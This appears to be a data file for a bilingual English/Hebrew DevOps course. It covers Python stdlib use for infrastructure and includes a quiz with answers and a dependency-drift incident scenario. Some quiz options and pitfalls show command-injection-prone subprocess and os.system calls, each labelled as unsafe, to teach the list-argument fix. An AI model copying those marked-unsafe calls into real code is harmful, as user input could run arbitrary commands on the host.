    for fut in as_completed(futs, timeout=120):
        host = futs[fut]
        try:
            h, state = fut.result()                     # re-raises the worker's exception here
            results[h] = state
        except Exception as e:
            failures[host] = repr(e)

print(f"{len(results)} ok, {len(failures)} failed")</pre>
<ul>
<li><code>max_workers</code> is a concurrency limit protecting the targets (SSH <code>MaxStartups</code> defaults to 10:30:100 on the bastion, API rate limits, DB connections).</li>
<li>Exceptions inside a worker are stored on the future and only raised by <code>.result()</code>. If you never call it, failures vanish silently.</li>
<li>CPU-bound work (hashing, parsing huge files): <code>ProcessPoolExecutor</code>. Thousands of concurrent HTTP calls: asyncio + httpx/aiohttp (<a href="#/lesson/py-asyncio-deep">asyncio in depth</a>). Threads vs processes vs the GIL: <a href="#/lesson/py-gil-free-threading">GIL and free-threading</a>.</li>
</ul>`,
        he: `<p>בדיקה של 200 שרתים ב-SSH או HTTP, 3 שניות כל אחד, לוקחת 10 דקות ברצף. העבודה היא IO-bound (המתנה לרשת), אז threads מקבילים אותה מצוין למרות ה-GIL (הוא משתחרר בזמן חסימה על sockets).</p>
<pre>from concurrent.futures import ThreadPoolExecutor, as_completed
import subprocess

def check(host: str) -&gt; tuple[str, str]:
    r = subprocess.run(["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=5", host,
                        "systemctl is-active nginx"],
                       capture_output=True, text=True, timeout=15)
    return host, r.stdout.strip() or r.stderr.strip()

results, failures = {}, {}
with ThreadPoolExecutor(max_workers=32) as pool:       # bounded: don't open 200 SSH sessions at once
    futs = {pool.submit(check, h): h for h in hosts}   # pass args, not a lambda (late binding!)
    for fut in as_completed(futs, timeout=120):
        host = futs[fut]
        try:
            h, state = fut.result()                     # re-raises the worker's exception here
            results[h] = state
        except Exception as e:
            failures[host] = repr(e)

print(f"{len(results)} ok, {len(failures)} failed")</pre>
<ul>
<li><code>max_workers</code> הוא הגבלת concurrency שמגינה על היעדים (ה-<code>MaxStartups</code> של SSH הוא 10:30:100 כברירת מחדל ב-bastion, rate limits של APIs, חיבורים ל-DB).</li>
<li>exceptions בתוך worker נשמרים על ה-future ונזרקים רק ב-<code>.result()</code>. אם אף פעם לא קוראים לו, הכשלונות נעלמים בשקט.</li>
<li>עבודה CPU-bound (hashing, פענוח קבצים ענקיים): <code>ProcessPoolExecutor</code>. אלפי קריאות HTTP במקביל: asyncio עם httpx או aiohttp (<a href="#/lesson/py-asyncio-deep">asyncio לעומק</a>). threads מול processes מול ה-GIL: <a href="#/lesson/py-gil-free-threading">GIL ו-free-threading</a>.</li>
</ul>`
      }
    },
    {
      h: { en: "signal for graceful shutdown, and HTTP: urllib vs requests vs httpx", he: "signal לכיבוי מסודר, ו-HTTP: urllib מול requests מול httpx" },
      body: {
        en: `<p>Kubernetes stops a Pod by sending <strong>SIGTERM</strong>, waiting <code>terminationGracePeriodSeconds</code> (default 30 s), then SIGKILL. Python installs a handler only for SIGINT (KeyboardInterrupt), not SIGTERM. Worse: if your process is <strong>PID 1</strong> in the container, the kernel ignores signals that have no handler, so a plain Python worker as PID 1 ignores SIGTERM entirely and every deploy waits 30 s and then gets killed mid-job.</p>
<pre>import signal, threading

stop = threading.Event()

def on_term(signum, frame):
    log.info("got %s, finishing current batch", signal.Signals(signum).name)
    stop.set()

signal.signal(signal.SIGTERM, on_term)
signal.signal(signal.SIGINT, on_term)

while not stop.is_set():
    batch = queue.receive(max_messages=10, wait_seconds=5)   # short waits so we notice stop
    for msg in batch:
        process(msg); msg.ack()
log.info("drained, exiting")</pre>
<ul>
<li>Use exec-form <code>CMD ["python", "-m", "app"]</code>. Shell form (<code>CMD python -m app</code>) makes <code>/bin/sh</code> PID 1, and sh doesn't forward SIGTERM. Or run a tiny init (<code>tini</code>, <code>docker run --init</code>).</li>
<li>Signal handlers run in the main thread between bytecodes: keep them tiny (set a flag). In asyncio use <code>loop.add_signal_handler</code>.</li>
</ul>
<table>
<tr><th></th><th><code>urllib.request</code> (stdlib)</th><th>requests</th><th>httpx</th></tr>
<tr><td>Install</td><td>Nothing</td><td>pip</td><td>pip</td></tr>
<tr><td>Default timeout</td><td><strong>None</strong> (waits forever)</td><td><strong>None</strong> (waits forever)</td><td>5 s</td></tr>
<tr><td>Connection pooling</td><td>No</td><td>With a <code>Session</code></td><td>With a <code>Client</code></td></tr>
<tr><td>Async, HTTP/2</td><td>No</td><td>No</td><td>Yes (<code>AsyncClient</code>, <code>http2=True</code>)</td></tr>
<tr><td>Use when</td><td>Zero-dependency scripts, health checks</td><td>Sync code, huge ecosystem</td><td>New code, sync or async</td></tr>
</table>
<pre>import urllib.request, json
req = urllib.request.Request("http://169.254.169.254/latest/api/token", method="PUT",
                             headers={"X-aws-ec2-metadata-token-ttl-seconds": "300"})
with urllib.request.urlopen(req, timeout=2) as r:      # ALWAYS pass timeout
    token = r.read().decode()</pre>
<p>Retries, pooling and timeouts for real API clients (boto3, httpx, the Kubernetes client) are in <a href="#/lesson/python-infra-toolbox">the Python infra toolbox</a>.</p>`,
        he: `<p>Kubernetes עוצר Pod על ידי שליחת <strong>SIGTERM</strong>, המתנה של <code>terminationGracePeriodSeconds</code> (ברירת מחדל 30 שניות), ואז SIGKILL. Python מתקין handler רק ל-SIGINT (KeyboardInterrupt), לא ל-SIGTERM. גרוע מזה: אם ה-process שלך הוא <strong>PID 1</strong> ב-container, ה-kernel מתעלם מסיגנלים שאין להם handler, אז worker פשוט של Python שרץ כ-PID 1 מתעלם מ-SIGTERM לגמרי, וכל deploy מחכה 30 שניות ואז הורג אותו באמצע עבודה.</p>
<pre>import signal, threading

stop = threading.Event()

def on_term(signum, frame):
    log.info("got %s, finishing current batch", signal.Signals(signum).name)
    stop.set()

signal.signal(signal.SIGTERM, on_term)
signal.signal(signal.SIGINT, on_term)

while not stop.is_set():
    batch = queue.receive(max_messages=10, wait_seconds=5)   # short waits so we notice stop
    for msg in batch:
        process(msg); msg.ack()
log.info("drained, exiting")</pre>
<ul>
<li>השתמש בצורת exec: <code>CMD ["python", "-m", "app"]</code>. צורת shell (<code>CMD python -m app</code>) הופכת את <code>/bin/sh</code> ל-PID 1, ו-sh לא מעביר את ה-SIGTERM הלאה. אפשר גם להריץ init קטן (<code>tini</code>, <code>docker run --init</code>).</li>
<li>signal handlers רצים ב-thread הראשי בין פקודות bytecode: שמור אותם קטנים (רק להדליק דגל). ב-asyncio משתמשים ב-<code>loop.add_signal_handler</code>.</li>
</ul>
<table>
<tr><th></th><th><code>urllib.request</code> (stdlib)</th><th>requests</th><th>httpx</th></tr>
<tr><td>התקנה</td><td>כלום</td><td>pip</td><td>pip</td></tr>
<tr><td>Timeout דיפולטי</td><td><strong>None</strong> (מחכה לנצח)</td><td><strong>None</strong> (מחכה לנצח)</td><td>5 שניות</td></tr>
<tr><td>Connection pooling</td><td>לא</td><td>עם <code>Session</code></td><td>עם <code>Client</code></td></tr>
<tr><td>Async, HTTP/2</td><td>לא</td><td>לא</td><td>כן (<code>AsyncClient</code>, <code>http2=True</code>)</td></tr>
<tr><td>מתי</td><td>סקריפטים בלי תלויות, health checks</td><td>קוד סינכרוני, אקוסיסטם ענק</td><td>קוד חדש, סינכרוני או async</td></tr>
</table>
<pre>import urllib.request, json
req = urllib.request.Request("http://169.254.169.254/latest/api/token", method="PUT",
                             headers={"X-aws-ec2-metadata-token-ttl-seconds": "300"})
with urllib.request.urlopen(req, timeout=2) as r:      # ALWAYS pass timeout
    token = r.read().decode()</pre>
<p>Retries, pooling ו-timeouts ל-clients אמיתיים של APIs (boto3, httpx, ה-client של Kubernetes) נמצאים ב<a href="#/lesson/python-infra-toolbox">ארגז הכלים של Python לתשתיות</a>.</p>`
      }
    }
  ],
  handsOn: [
    { cmd: `python -c "import subprocess; r=subprocess.run(['ls','/nope'], capture_output=True, text=True); print(r.returncode, r.stderr)"; python -c "import subprocess; subprocess.run(['ls','/nope'], check=True)"`, what: { en: "Without check=True a failure is just a return code you can forget; with it you get CalledProcessError.", he: "בלי check=True כישלון הוא רק return code שקל לשכוח; איתו מקבלים CalledProcessError." } },
    { cmd: `python -c "import subprocess; subprocess.run(['sleep','10'], timeout=1)"`, what: { en: "See TimeoutExpired: the child is killed after 1 second.", he: "תראה TimeoutExpired: ה-child נהרג אחרי שנייה." } },
    { cmd: `python -c "from datetime import datetime, timezone; print(datetime.utcnow().tzinfo, datetime.now(timezone.utc).isoformat())"`, what: { en: "utcnow() is naive (tzinfo None) and deprecated; now(timezone.utc) is aware.", he: "utcnow() נאיבי (tzinfo הוא None) ו-deprecated; now(timezone.utc) כולל timezone." } },
    { cmd: `docker run --rm --name t python:3.13-slim python -c "import time; time.sleep(600)" & sleep 2; time docker stop t`, what: { en: "Python as PID 1 without a SIGTERM handler: docker stop waits the full 10 s grace period and then kills it.", he: "Python כ-PID 1 בלי handler ל-SIGTERM: docker stop מחכה את כל 10 שניות החסד ואז הורג אותו." } },
    { cmd: `python -m http.server 8000 --bind 127.0.0.1 & python -c "import urllib.request; print(urllib.request.urlopen('http://127.0.0.1:8000', timeout=2).status)"`, what: { en: "Two stdlib tools in one line: a quick file server and an HTTP client with an explicit timeout.", he: "שני כלים מהספרייה הסטנדרטית בשורה אחת: שרת קבצים מהיר ו-client של HTTP עם timeout מפורש." } }
  ],
  mnemonic: {
    en: "Path not strings, list not shell, check and timeout, log not print, UTC not utcnow, pool with a limit, catch SIGTERM.",
    he: "Path ולא מחרוזות, list ולא shell, check ו-timeout, log ולא print, UTC ולא utcnow, pool עם הגבלה, ותופסים SIGTERM."
  },
  pitfalls: [
    { en: "subprocess.run(f\"... {user_value}\", shell=True): command injection. Pass a list of arguments; the value becomes one argv element no matter what it contains.", he: "subprocess.run(f\"... {user_value}\", shell=True): הזרקת פקודות. העבר list של ארגומנטים; הערך הופך לאיבר argv אחד, לא משנה מה יש בו." },
    { en: "No timeout anywhere: requests, urllib and subprocess wait forever by default, so one dead host freezes the whole cron job and the next run piles on top.", he: "אין timeout בשום מקום: requests, urllib ו-subprocess מחכים לנצח כברירת מחדל, אז שרת מת אחד מקפיא את כל ה-cron job והריצה הבאה נערמת מעליו." },
    { en: "Calling logging.basicConfig or adding handlers inside a library module: duplicate log lines and configuration the application can't control.", he: "קריאה ל-logging.basicConfig או הוספת handlers בתוך מודול של ספרייה: שורות לוג כפולות והגדרות שהאפליקציה לא יכולה לשלוט בהן." },
    { en: "Python as PID 1 with shell-form CMD or no SIGTERM handler: every rollout waits the full grace period and then SIGKILLs in-flight work.", he: "Python כ-PID 1 עם CMD בצורת shell או בלי handler ל-SIGTERM: כל rollout מחכה את כל זמן החסד ואז הורג עם SIGKILL עבודה שבאמצע." }
  ],
  interview: [
    {
      q: { en: "Your Python worker takes 30 seconds to stop on every deploy and sometimes loses messages. Why, and how do you fix it?", he: "ה-worker שלך ב-Python לוקח 30 שניות לעצור בכל deploy ולפעמים מאבד הודעות. למה, ואיך מתקנים?" },
      a: { en: "Kubernetes sends SIGTERM and waits terminationGracePeriodSeconds before SIGKILL. Python has no default SIGTERM handler, and as PID 1 in the container the kernel ignores unhandled signals, so nothing happens until SIGKILL at 30 s, which kills in-flight messages (lost if they were acked before processing). Fix: exec-form CMD (or tini) so Python receives the signal; install a SIGTERM handler that sets a stop flag; make the loop check it between batches with short receive timeouts; ack only after processing; finish the current batch and exit 0 well within the grace period; add a preStop hook if the load balancer needs time to deregister.", he: "Kubernetes שולח SIGTERM ומחכה terminationGracePeriodSeconds לפני SIGKILL. ל-Python אין handler דיפולטי ל-SIGTERM, וכ-PID 1 ב-container ה-kernel מתעלם מסיגנלים בלי handler, אז שום דבר לא קורה עד ה-SIGKILL אחרי 30 שניות, שהורג הודעות באמצע עיבוד (והן אובדות אם עשו להן ack לפני העיבוד). תיקון: CMD בצורת exec (או tini) כדי ש-Python יקבל את הסיגנל; handler ל-SIGTERM שמדליק דגל עצירה; הלולאה בודקת אותו בין batches עם timeouts קצרים לקבלה; ack רק אחרי העיבוד; מסיימים את ה-batch הנוכחי ויוצאים עם 0 הרבה לפני סוף זמן החסד; ו-preStop hook אם ה-load balancer צריך זמן להוציא את ה-Pod." }
    },
    {
      q: { en: "You need to run a command on 500 servers and collect results. How would you do it in Python with only the standard library?", he: "צריך להריץ פקודה על 500 שרתים ולאסוף תוצאות. איך תעשה את זה ב-Python רק עם הספרייה הסטנדרטית?" },
      a: { en: "ThreadPoolExecutor with a bounded max_workers (say 32-50, respecting bastion MaxStartups and target load), submitting subprocess.run(['ssh', '-o', 'BatchMode=yes', '-o', 'ConnectTimeout=5', host, cmd], capture_output=True, text=True, timeout=...) per host. Iterate as_completed with an overall timeout, call .result() in try/except to collect per-host errors, and report ok/failed counts plus the failures. Threads are fine because the work is IO-bound; the GIL is released while waiting. For thousands of hosts or richer needs, asyncssh with asyncio, or a tool like Ansible.", he: "ThreadPoolExecutor עם max_workers מוגבל (נגיד 32-50, בהתחשב ב-MaxStartups של ה-bastion ובעומס על היעדים), ולכל שרת submit של subprocess.run(['ssh', '-o', 'BatchMode=yes', '-o', 'ConnectTimeout=5', host, cmd], capture_output=True, text=True, timeout=...). עוברים על as_completed עם timeout כולל, קוראים ל-result() בתוך try/except כדי לאסוף שגיאות לכל שרת, ומדווחים כמה הצליחו וכמה נכשלו ואת הכשלונות. threads מתאימים כי העבודה IO-bound; ה-GIL משתחרר בזמן ההמתנה. לאלפי שרתים או לצרכים מורכבים יותר: asyncssh עם asyncio, או כלי כמו Ansible." }
    }
  ],
  quiz: [
    {
      q: { en: "Which subprocess call is safe when 'branch' comes from a web request?", he: "איזו קריאה ל-subprocess בטוחה כש-'branch' מגיע מבקשת web?" },
      options: [ { en: "subprocess.run(f\"git checkout {branch}\", shell=True)", he: "subprocess.run(f\"git checkout {branch}\", shell=True)" }, { en: "os.system(\"git checkout \" + branch)", he: "os.system(\"git checkout \" + branch)" }, { en: "subprocess.run([\"git\", \"checkout\", \"--\", branch], check=True)", he: "subprocess.run([\"git\", \"checkout\", \"--\", branch], check=True)" }, { en: "subprocess.run(\"git checkout \" + branch.strip(), shell=True)", he: "subprocess.run(\"git checkout \" + branch.strip(), shell=True)" } ],
      answer: 2,
      explain: { en: "With a list there is no shell, so ';', '|' or '$( )' in the value are just characters in one argument. The '--' also stops a value like '-f' from being read as an option.", he: "עם list אין shell, אז ';', '|' או '$( )' בערך הם סתם תווים בארגומנט אחד. ה-'--' גם מונע מערך כמו '-f' להתפרש כאפשרות." }
    },
    {
      q: { en: "What is the default timeout of requests.get(url) and urllib.request.urlopen(url)?", he: "מה ה-timeout הדיפולטי של requests.get(url) ושל urllib.request.urlopen(url)?" },
      options: [ { en: "5 seconds", he: "5 שניות" }, { en: "30 seconds", he: "30 שניות" }, { en: "None: they can wait forever", he: "None: הם יכולים לחכות לנצח" }, { en: "60 seconds", he: "60 שניות" } ],
      answer: 2,
      explain: { en: "Both default to no timeout (urllib uses the global socket default, None unless changed). httpx defaults to 5 s. Always pass timeout explicitly.", he: "לשניהם אין timeout כברירת מחדל (urllib משתמש בברירת המחדל הגלובלית של socket, שהיא None אם לא שינו אותה). ל-httpx יש 5 שניות כברירת מחדל. תמיד העבר timeout במפורש." }
    },
    {
      q: { en: "Why does a Python process running as PID 1 in a container ignore docker stop / kubectl delete until SIGKILL?", he: "למה process של Python שרץ כ-PID 1 ב-container מתעלם מ-docker stop או kubectl delete עד ה-SIGKILL?" },
      options: [ { en: "The GIL blocks signals", he: "ה-GIL חוסם סיגנלים" }, { en: "PID 1 ignores signals it has no handler for, and Python installs none for SIGTERM", he: "PID 1 מתעלם מסיגנלים שאין לו handler עבורם, ו-Python לא מתקין handler ל-SIGTERM" }, { en: "Containers can't receive signals", he: "containers לא יכולים לקבל סיגנלים" }, { en: "Python only listens to SIGHUP", he: "Python מקשיב רק ל-SIGHUP" } ],
      answer: 1,
      explain: { en: "The kernel protects PID 1 from default signal actions. Install a SIGTERM handler, or run under tini / docker --init.", he: "ה-kernel מגן על PID 1 מפעולות ברירת מחדל של סיגנלים. התקן handler ל-SIGTERM, או הרץ מתחת ל-tini או docker --init." }
    },
    {
      q: { en: "Where should logging handlers and levels be configured?", he: "איפה צריך להגדיר את ה-handlers והרמות של logging?" },
      options: [ { en: "In every module that logs", he: "בכל מודול שכותב לוג" }, { en: "Once, at the application entry point", he: "פעם אחת, בנקודת הכניסה של האפליקציה" }, { en: "In each library's __init__.py", he: "ב-__init__.py של כל ספרייה" }, { en: "Nowhere: use print", he: "בשום מקום: משתמשים ב-print" } ],
      answer: 1,
      explain: { en: "Modules get loggers with getLogger(__name__); the app configures handlers once, and the hierarchy routes everything.", he: "מודולים מקבלים loggers עם getLogger(__name__); האפליקציה מגדירה handlers פעם אחת, וההיררכיה מנתבת את הכל." }
    }
  ],
  related: ["python-infra-toolbox", "py-production-services", "py-gil-free-threading", "pr-time-timestamps", "pr-encoding-serialization", "py-iterators-generators-decorators"]
});

INFRA.glossary.push({ term: "subprocess.run", track: "python", def: { en: "The stdlib way to run external commands: pass a list of args (no shell), check=True to raise on failure, and a timeout.", he: "הדרך של הספרייה הסטנדרטית להריץ פקודות חיצוניות: מעבירים list של ארגומנטים (בלי shell), check=True כדי לזרוק בכישלון, ו-timeout." }, lesson: "py-stdlib-for-infra", aliases: ["subprocess"] });
INFRA.glossary.push({ term: "ThreadPoolExecutor", track: "python", def: { en: "A concurrent.futures pool that runs functions on a bounded set of threads; ideal for parallel IO-bound calls (SSH, HTTP) despite the GIL.", he: "pool של concurrent.futures שמריץ פונקציות על סט מוגבל של threads; אידיאלי לקריאות IO-bound במקביל (SSH, HTTP) למרות ה-GIL." }, lesson: "py-stdlib-for-infra", aliases: ["concurrent.futures", "ProcessPoolExecutor"] });
INFRA.glossary.push({ term: "pathlib", track: "python", def: { en: "The stdlib object-oriented filesystem path API (Path('/etc') / 'app.toml', read_text, glob, mkdir), replacing os.path string juggling.", he: "ה-API של הספרייה הסטנדרטית לנתיבים כאובייקטים (Path('/etc') / 'app.toml', read_text, glob, mkdir), במקום משחקי מחרוזות עם os.path." }, lesson: "py-stdlib-for-infra" });

INFRA.scenarios.push({
  id: "py-dependency-drift",
  icon: "🐍",
  title: { en: "Works on my machine: the transitive dependency that moved", he: "אצלי זה עובד: התלות הטרנזיטיבית שזזה" },
  start: "s1",
  steps: {
    s1: {
      text: { en: "14:07. A one-line copy change to the 'orders-api' Flask service was deployed 10 minutes ago. The rollout is stuck: new Pods are in CrashLoopBackOff, old Pods still serve traffic, but the HPA wants to scale up and can't. The developer says 'it runs fine on my laptop'. What do you do first?", he: "14:07. שינוי של שורה אחת בטקסט בשירות ה-Flask בשם 'orders-api' נפרס לפני 10 דקות. ה-rollout תקוע: ה-Pods החדשים ב-CrashLoopBackOff, ה-Pods הישנים עדיין מגישים traffic, אבל ה-HPA רוצה להגדיל ולא מצליח. המפתח אומר 'אצלי בלפטופ זה רץ מצוין'. מה אתה עושה קודם?" },
      data: "$ kubectl -n orders get pods\nNAME                          READY   STATUS             RESTARTS   AGE\norders-api-7d9c5b7f6-2xkqp    0/1     CrashLoopBackOff   6          9m\norders-api-7d9c5b7f6-9wq7d    0/1     CrashLoopBackOff   6          9m\norders-api-5f6b8c9d4-lmv2r    1/1     Running            0          3d\norders-api-5f6b8c9d4-t8hcz    1/1     Running            0          3d\n\n$ kubectl -n orders logs orders-api-7d9c5b7f6-2xkqp\n  File \"/app/.venv/lib/python3.12/site-packages/flask/app.py\", line 30, in <module>\n    from werkzeug.urls import url_quote\nImportError: cannot import name 'url_quote' from 'werkzeug.urls'",
      choices: [
        { label: { en: "Roll back now: kubectl rollout undo, which points the Deployment back at the previous ReplicaSet and its image", he: "rollback עכשיו: kubectl rollout undo, שמחזיר את ה-Deployment ל-ReplicaSet הקודם ול-image שלו" }, next: "s2", score: 15,
          feedback: { en: "Mitigate first. The old ReplicaSet references the old image, which contains the old, working dependency set.", he: "קודם מקטינים נזק. ה-ReplicaSet הישן מצביע על ה-image הישן, שמכיל את סט התלויות הישן שעובד." } },
        { label: { en: "Revert the copy change in git and let the pipeline build and deploy the revert", he: "לעשות revert לשינוי הטקסט ב-git ולתת ל-pipeline לבנות ולפרוס את ה-revert" }, next: "s1b", score: -10,
          feedback: { en: "The copy change can't cause an ImportError inside Flask. And the pipeline rebuilds the image from scratch, so it will resolve dependencies again.", he: "שינוי טקסט לא יכול לגרום ל-ImportError בתוך Flask. וה-pipeline בונה את ה-image מאפס, כך שהוא יפתור שוב את התלויות." } },
        { label: { en: "Delete the crashing Pods so they get rescheduled on other nodes", he: "למחוק את ה-Pods שקורסים כדי שיתוזמנו על nodes אחרים" }, next: "s1c", score: -5,
          feedback: { en: "An ImportError is in the image, not the node. Every replacement Pod crashes the same way.", he: "ImportError נמצא ב-image, לא ב-node. כל Pod חלופי יקרוס באותה דרך." } }
      ]
    },
    s1b: {
      text: { en: "14:24. The revert built and deployed. Same CrashLoopBackOff, same ImportError. A rebuild of yesterday's code produced a broken image too. Traffic is rising toward the evening peak.", he: "14:24. ה-revert נבנה ונפרס. אותו CrashLoopBackOff, אותו ImportError. גם build מחדש של הקוד של אתמול יצר image שבור. ה-traffic עולה לקראת שיא הערב." },
      choices: [
        { label: { en: "Stop rebuilding. Roll back to the previous ReplicaSet / image digest that is still running", he: "להפסיק לבנות מחדש. לעשות rollback ל-ReplicaSet הקודם, ל-digest של ה-image שעדיין רץ" }, next: "s2", score: 5,
          feedback: { en: "Right move, 17 minutes late. A known-good artifact beats a rebuild of known-good source.", he: "המהלך הנכון, באיחור של 17 דקות. artifact שידוע שעובד עדיף על build מחדש של קוד שידוע שעובד." } },
        { label: { en: "Rebuild again with --no-cache, maybe the cache is corrupt", he: "לבנות שוב עם --no-cache, אולי ה-cache מקולקל" }, next: "lose", score: -15,
          feedback: { en: "Without a cache the resolver fetches even fresher versions. It fails the same way and you lose another 15 minutes during the peak.", he: "בלי cache ה-resolver מושך גרסאות אפילו חדשות יותר. זה נכשל באותה דרך ואתה מאבד עוד 15 דקות בזמן השיא." } }
      ]
    },
    s1c: {
      text: { en: "The new Pods land on other nodes and crash with the identical ImportError. Two minutes lost.", he: "ה-Pods החדשים נוחתים על nodes אחרים וקורסים עם אותו ImportError בדיוק. שתי דקות הלכו." },
      choices: [
        { label: { en: "Roll back to the previous ReplicaSet", he: "rollback ל-ReplicaSet הקודם" }, next: "s2", score: 5,
          feedback: { en: "Good. Image problems are fixed by changing the image.", he: "טוב. בעיות של image פותרים על ידי החלפת ה-image." } }
      ]
    },
    s2: {
      text: { en: "Rolled back. All Pods run the old image, errors are gone, the HPA scales out. Now: why does a fresh build fail when the code barely changed? The Dockerfile runs 'pip install -r requirements.txt'.", he: "ה-rollback בוצע. כל ה-Pods מריצים את ה-image הישן, השגיאות נעלמו, ה-HPA מגדיל. עכשיו: למה build חדש נכשל כשהקוד כמעט לא השתנה? ה-Dockerfile מריץ 'pip install -r requirements.txt'." },
      data: "requirements.txt\n  flask==2.2.5\n  gunicorn==21.2.0\n  psycopg2-binary==2.9.9\n  boto3\n\nDockerfile\n  FROM python:3.12-slim\n  COPY requirements.txt .\n  RUN pip install -r requirements.txt\n  COPY . .",
      choices: [
        { label: { en: "Diff the installed packages: run pip freeze in the old image and in the new broken image", he: "להשוות את החבילות המותקנות: להריץ pip freeze ב-image הישן וב-image החדש השבור" }, next: "s3", score: 15,
          feedback: { en: "Compare the artifacts, not the source. The difference is in what got installed.", he: "משווים את ה-artifacts, לא את הקוד. ההבדל הוא במה שהותקן." } },
        { label: { en: "Ask the developer to push their laptop's venv into the image since it works there", he: "לבקש מהמפתח לדחוף את ה-venv מהלפטופ שלו לתוך ה-image, כי שם זה עובד" }, next: "s2b", score: -10,
          feedback: { en: "A venv is tied to its absolute path, OS and interpreter build. A macOS venv can't even run in a Linux container.", he: "venv קשור לנתיב המוחלט, למערכת ההפעלה ול-build של ה-interpreter. venv מ-macOS אפילו לא ירוץ ב-container של Linux." } }
      ]
    },
    s2b: {
      text: { en: "The copied venv fails immediately: its bin/python symlink points at /opt/homebrew/... which doesn't exist in the container, and its wheels are macOS arm64 builds.", he: "ה-venv שהועתק נכשל מיד: ה-symlink של bin/python מצביע על /opt/homebrew/... שלא קיים ב-container, וה-wheels שבו נבנו ל-macOS arm64." },
      choices: [
        { label: { en: "Go back to comparing pip freeze between the old and new images", he: "לחזור להשוואה של pip freeze בין ה-image הישן לחדש" }, next: "s3", score: 5,
          feedback: { en: "Back on track.", he: "חזרת למסלול." } }
      ]
    },
    s3: {
      text: { en: "The diff is small. Flask is pinned, but its dependency Werkzeug isn't. Flask 2.2 only requires Werkzeug>=2.2.2, so the rebuild pulled the brand-new Werkzeug 3.0, which removed url_quote. The developer's laptop venv was created months ago and still has 2.3.7. What is the fix you ship today?", he: "ההבדל קטן. Flask נעול, אבל התלות שלו Werkzeug לא. Flask 2.2 דורש רק Werkzeug>=2.2.2, אז ה-build מחדש משך את Werkzeug 3.0 החדש לגמרי, שהסיר את url_quote. ה-venv בלפטופ של המפתח נוצר לפני חודשים ועדיין יש בו 2.3.7. איזה תיקון אתה מוציא היום?" },
      data: "$ diff <(docker run --rm orders-api@sha256:5f6b... pip freeze) <(docker run --rm orders-api@sha256:7d9c... pip freeze)\n< boto3==1.34.162\n> boto3==1.35.24\n< botocore==1.34.162\n> botocore==1.35.24\n< Werkzeug==2.3.7\n> Werkzeug==3.0.0",
      choices: [
        { label: { en: "Generate a full lock with hashes for every transitive dependency (uv lock or pip-compile --generate-hashes), install it with uv sync --frozen in the Dockerfile, and fail CI if the lock is stale", he: "לייצר lock מלא עם hashes לכל תלות טרנזיטיבית (uv lock או pip-compile --generate-hashes), להתקין אותו עם uv sync --frozen ב-Dockerfile, ולהכשיל את ה-CI אם ה-lock לא מעודכן" }, next: "s4", score: 15,
          feedback: { en: "This fixes the class of bug, not just Werkzeug. boto3 was floating too; next week it would be something else.", he: "זה מתקן את כל משפחת הבאגים, לא רק את Werkzeug. גם boto3 צף; בשבוע הבא זה היה משהו אחר." } },
        { label: { en: "Add 'Werkzeug<3' to requirements.txt and redeploy", he: "להוסיף 'Werkzeug<3' ל-requirements.txt ולפרוס מחדש" }, next: "s4", score: 5,
          feedback: { en: "Unblocks today, but every other transitive dependency still floats. Fine as a hotfix only if the lockfile follows this week.", he: "משחרר את היום, אבל כל שאר התלויות הטרנזיטיביות עדיין צפות. בסדר כ-hotfix רק אם ה-lockfile מגיע עוד השבוע." } },
        { label: { en: "Upgrade to Flask 3 right now so it matches Werkzeug 3", he: "לשדרג עכשיו ל-Flask 3 כדי שיתאים ל-Werkzeug 3" }, next: "s3b", score: -5,
          feedback: { en: "A major framework upgrade under incident pressure, untested, on a Friday-style afternoon. It also leaves everything else unpinned.", he: "שדרוג major של framework בלחץ של תקלה, בלי בדיקות, באחר צהריים של יום שישי. וגם כל השאר נשאר לא נעול." } }
      ]
    },
    s3b: {
      text: { en: "Flask 3 builds, but two extensions the service uses haven't released compatible versions, and the test suite has 14 failures. You are now debugging a migration instead of fixing the build.", he: "Flask 3 נבנה, אבל שתי הרחבות שהשירות משתמש בהן עוד לא שחררו גרסאות תואמות, ויש 14 כשלונות בבדיקות. עכשיו אתה מדבג מיגרציה במקום לתקן את ה-build." },
      choices: [
        { label: { en: "Park the upgrade in its own PR; pin the current working set with a full lockfile first", he: "להעביר את השדרוג ל-PR נפרד; קודם לנעול את הסט שעובד היום עם lockfile מלא" }, next: "s4", score: 5,
          feedback: { en: "Stabilize first, upgrade deliberately later.", he: "קודם מייצבים, ואחר כך משדרגים בצורה מכוונת." } }
      ]
    },
    s4: {
      text: { en: "The locked build passes and goes to staging. Before prod: how does this artifact get to production?", he: "ה-build הנעול עובר ומגיע ל-staging. לפני פרודקשן: איך ה-artifact הזה מגיע לפרודקשן?" },
      choices: [
        { label: { en: "Promote the exact image digest tested in staging to prod; never rebuild per environment", he: "לקדם לפרודקשן את אותו digest בדיוק שנבדק ב-staging; אף פעם לא build מחדש לכל סביבה" }, next: "s5", score: 15,
          feedback: { en: "Build once, promote by digest. What you tested is byte-for-byte what you run.", he: "build פעם אחת, וקידום לפי digest. מה שבדקת זה בדיוק, עד הבית, מה שרץ." } },
        { label: { en: "Let the prod pipeline build its own image from the same commit, as it does today", he: "לתת ל-pipeline של פרודקשן לבנות image משלו מאותו commit, כמו היום" }, next: "s5", score: 0,
          feedback: { en: "With a lock and hashes this is now mostly reproducible, but the base image tag (python:3.12-slim) still moves. Pin it by digest, or better, promote the tested image.", he: "עם lock ו-hashes זה כבר כמעט משוחזר, אבל ה-tag של ה-image הבסיסי (python:3.12-slim) עדיין זז. נעל אותו לפי digest, או עדיף, קדם את ה-image שנבדק." } }
      ]
    },
    s5: {
      text: { en: "Prod is healthy on the new image. Last decision: how do you keep this from happening again without freezing dependencies forever?", he: "פרודקשן בריא עם ה-image החדש. החלטה אחרונה: איך מונעים חזרה של זה בלי להקפיא את התלויות לנצח?" },
      choices: [
        { label: { en: "Renovate/Dependabot opens grouped weekly PRs that update uv.lock and run the full test suite; nightly pip-audit on the lock; developers run uv sync so laptops match the lock too", he: "Renovate/Dependabot פותחים PRs שבועיים מקובצים שמעדכנים את uv.lock ומריצים את כל הבדיקות; pip-audit לילי על ה-lock; המפתחים מריצים uv sync כדי שגם הלפטופים יתאימו ל-lock" }, next: "win", score: 15,
          feedback: { en: "Upgrades become small, tested, reviewable events instead of surprises during deploys, and 'works on my machine' disappears because every machine installs the same lock.", he: "שדרוגים הופכים לאירועים קטנים, בדוקים ושאפשר לסקור, במקום הפתעות בזמן deploy, ו'אצלי זה עובד' נעלם כי כל מכונה מתקינה את אותו lock." } },
        { label: { en: "Never update dependencies again; the lock is the lock", he: "לא לעדכן תלויות יותר אף פעם; ה-lock הוא ה-lock" }, next: "lose", score: -10,
